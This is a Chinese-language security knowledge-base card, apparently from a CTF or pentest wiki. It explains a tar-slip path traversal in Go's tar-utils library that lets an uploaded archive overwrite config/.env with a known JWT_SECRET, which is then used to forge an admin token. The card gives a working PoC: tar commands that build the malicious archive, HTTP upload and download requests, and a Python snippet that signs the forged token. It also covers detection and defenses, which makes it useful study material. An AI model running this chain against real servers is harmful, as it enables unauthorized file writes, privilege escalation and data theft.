---
id: web-generic-file-upload-go-tar-utils-slip-config-jwt-forgery
title: Go tar-utils 解压路径穿越覆盖 .env：outputPath 丢弃首段路径，篡改 JWT 密钥伪造管理员
type: scenario
domain: web
path: web/generic/file-upload
technique: tar-utils-outputpath-slip-config-jwt-forgery
tags:
- web
- file-upload
- archive
- tar
- go
- path-traversal
- arbitrary-write
- config-overwrite
- jwt
- admin-forgery
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1094
  verified_at: '2026-12-12T21:51:26+08:00'
  notes: 已对照原文全文与7张图片核对：outputPath elems[1:] 丢首段、需4层../、tar -P/--transform构造、LoginHandler每次LoadEnv热加载、HS256已知密钥abc伪造IsAdmin均与图文一致；未执行PoC
url: /docs/web/generic/file-upload/web-generic-file-upload-go-tar-utils-slip-config-jwt-forgery/
draft: false
kb_aliases:
- Go tar 解压漏洞
- tar-utils 路径穿越
- tar slip
- tar 解压目录穿越
- outputPath 丢弃首段路径
- 覆盖 .env 伪造 JWT
- 配置覆盖篡改 JWT 密钥
---

## 一句话结论

Go Web 若用 `github.com/whyrusleeping/tar-utils` 解压用户上传的 tar，其 `outputPath` 会把条目名按 `/` 切分后丢掉第一段再拼到解压目录，攻击者在条目标名里多写一层 `../`（如 `../../../../config/.env`）即可穿越到解压目录外覆盖 `.env`；配置文件在每次登录时被重新加载，写入已知的 `JWT_SECRET` 后用该密钥重新签发 `IsAdmin: true` 的 token，即完成管理员伪造。

## 原理

- tar 条目标名（`tar.Header.Name`）完全由攻击者控制。tar-utils 的 `Extractor.Extract` 循环 `tarReader.Next()`，按 `Typeflag` 把 `TypeDir`/`TypeReg`/`TypeSymlink` 条目分发到 `extractDir`/`extractFile`/`extractSymlink`。
- `extractFile` 第一步调用 `path, err := te.outputPath(h.Name)`。`outputPath` 的实现是：
  - `elems := strings.Split(tarPath, "/")`，`elems = elems[1:]`（注释 "remove original root"），再 `strings.Join(elems, "/")`；
  - `outPath = gopath.Join(te.Path, outPath)`，可选 `SanitizePathFunc`，否则 `fp.FromSlash`。
- 该“去掉第一段”的归一化是为以 `/` 开头的绝对归档路径设计的：绝对路径切分后第一个元素是空串，去掉它等价于去掉前导 `/`。但对不含前导 `/` 的条目，被去掉的是真实的第一段路径；对 `../../../../...` 这类条目，被吃掉的是一个 `..`（因此用常规 3 层 `../` 不够，要写 4 层）。
- `gopath.Join` 会对结果做 Clean 并解析 `..`，且不校验结果是否仍在 `te.Path` 之下——这就是 Tar Slip（解压路径穿越）成立的原因：条目名是数据，却被当作受信任的相对路径直接解析。
- 应用侧 `extractTar` 把归档解压到 `./assets/extracted/<userID>`（相对应用根 3 层深）。条目 `../../../../config/.env` 经 `outputPath` 丢掉一个 `..` 后剩 3 个，正好退回应用根并落到 `config/.env`。
- 影响升级的关键在配置热加载：`LoginHandler` 每次处理登录都先调用 `config.LoadEnv()`，用 `godotenv.Read()` 重新读取 `.env` 并设置 `JWTKey = []byte(env["JWT_SECRET"])`，覆盖立即生效、无需重启。攻击者知道自己写入的密钥，就可以用 HS256 自行签发 `{"UserID":1,"IsAdmin":true}`；中间件 `jwt.ParseWithClaims` 用的正是同一份 `config.JWTKey`，验签通过并把 `isAdmin` 放进请求上下文，攻击者由此获得管理员能力（如下载管理员文件）。

## 触发条件

- 存在“上传 tar + 服务端解压”的功能（本例任意登录用户即可上传至 `./assets/uploads`，随后自动解压）。
- 解压使用 tar-utils 这类“丢弃条目首段路径 + Join 后不校验边界”的实现；解压目标是可预测的相对目录。
- 进程对解压目录之外、相对路径可达的目标文件有写权限，且攻击者能推断相对深度（如 `assets/extracted/<uid>` 到应用根的层数）。
- 目标配置文件在运行期会被重新加载（每次登录/每请求）或应用可被触发重启；其中的 JWT 密钥为对称签名且 token 内的管理员布尔值被直接信任。

## 利用步骤

1. 注册或登录普通账号，进入文件上传功能（上传接口位于 JWT 中间件之后）。
2. 根据解压目录推算相对深度：`./assets/extracted/<uid>` 到应用根为 3 层；因库会吃掉第一个 `..`，条目名需 4 个前导 `../`。
3. 构造恶意 tar（两种方式任选）：
   - 在 4 层深的目录放置 `.env` 并用 `tar -cPvf evil.tar ../../../../.env` 打包。`-P` 保留路径原样（包括 `../`）；不加 `-P` 时 tar 会把路径转为相对形式/剥离前缀，可能构造失败。
   - 或从本地普通路径出发，用 `--transform 's,exp/,exp/../../../,' exp/.env` 在打包时正则改写归档内成员名，效果等价。
4. 上传 tar：服务端把它保存到 `assets/uploads/` 后解压，`config/.env` 被覆盖为可控内容（如 `JWT_SECRET=abc`）。
5. 重新发起一次登录请求触发 `LoadEnv()`（旧密钥签发的 token 同时全部失效），使应用加载新的 `JWT_SECRET`。
6. 用已知密钥以 HS256 签发 `{"UserID":1,"IsAdmin":true,"exp":<未来时间>}`，替换 `token` Cookie，访问管理员受限接口（如文件下载）读取目标文件。

## PoC

```bash
# 构造恶意 tar：条目名 ../../../../.env，4 层 ../（首段会被 tar-utils 吃掉一层）
echo 'JWT_SECRET=abc' > ../../../../.env
tar -cPvf evil.tar ../../../../.env

# 等价变体：从普通路径打包，用 --transform 改写归档内成员名
# echo 'JWT_SECRET=abc' > exp/.env
# tar --create --file=evil.tar --transform 's,exp/,exp/../../../,' exp/.env
```

```http
POST /upload HTTP/1.1
Host: target
Cookie: token=<普通用户 JWT>
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="evil.tar"
Content-Type: application/x-tar

<evil.tar bytes>
--X--
```

```python
import time, jwt
# .env 被覆盖且应用重新 LoadEnv 后，用受控密钥伪造管理员 token
token = jwt.encode({"UserID": 1, "IsAdmin": True, "exp": int(time.time()) + 3600},
                   "abc", algorithm="HS256")
print(token)
```

```http
GET /download/<管理员文件ID> HTTP/1.1
Host: target
Cookie: token=<上一步伪造的 JWT>
```

预期：`.env` 被写入 `JWT_SECRET=abc`；重新登录后应用以此密钥验签，伪造的 `IsAdmin: true` token 被接受，管理员文件（如 flag）可下载。

## 变体与关联

- 变体：条目名以 `/` 开头（如 `/../../../config/.env`）时，切分后第一个元素是空串，只会丢掉空串、`..` 全保留，因此 3 层 `../` 即可——可据此指纹识别并适配实现的丢段行为。
- 变体：覆盖其他会被加载或执行的文件（模板、路由/插件配置、cron、authorized_keys）；对 Go 应用覆盖源码通常还需重新编译，配置类文件收益最高。
- 变体：tar-utils 同时支持 symlink 条目，可与软链接读写手法组合（见关联卡）。
- 关联：[[web-generic-file-upload-zip-slip-webshell-write]]（zip 版路径穿越任意写）、[[web-generic-file-upload-archive-symlink-extract-read-write]]（压缩包软链接任意读写）、[[web-generic-file-upload-node-tar-hardlink-linkpath-traversal]]（node-tar 硬链接越界）；JWT 已知密钥伪造见 `web/generic/jwt` 下的配置硬编码/弱密钥卡。
- 边界：解压器对每条目做 realpath/前缀校验或拒绝 `..`、解压目录与敏感文件隔离、密钥不从可写文件加载、配置需重启才生效且无法触发时，链条受阻或降级为普通任意文件写。

## 检测与防御

- 检测：归档条目名含 `..`、绝对路径或以 `/` 开头；解压目录边界之外出现新写入（尤其 `.env`、config、模板）；`.env` 的 mtime/内容异常变化；同一账号上传 tar 后紧接出现管理员身份请求或 JWT 签名密钥轮换；JWT 签名有效但 claims 与真实账号权限不符。
- 防御：
  - 解压前逐条目校验：`dest := filepath.Join(base, name)` 后 `filepath.Rel(base, dest)`，拒绝 `rel` 以 `..` 开头或为绝对路径；拒绝绝对条目名及链接类条目（symlink/hardlink）。
  - 不要只依赖 `filepath.Join`/`Clean` 的结果；使用 Go 1.24+ 的 `os.Root` 或带安全校验的成熟解压库。
  - 解压到隔离临时目录、以低权限用户执行，与配置文件不在同一目录树；敏感配置只读挂载。
  - JWT 密钥放环境变量/密钥管理服务，不从 Web 可写目录加载；管理员权限不要仅凭 token 内布尔值，改用非对称签名并校验 kid 白名单。
  - 确需热加载 `.env` 时校验文件权限/归属，并对密钥变更告警。
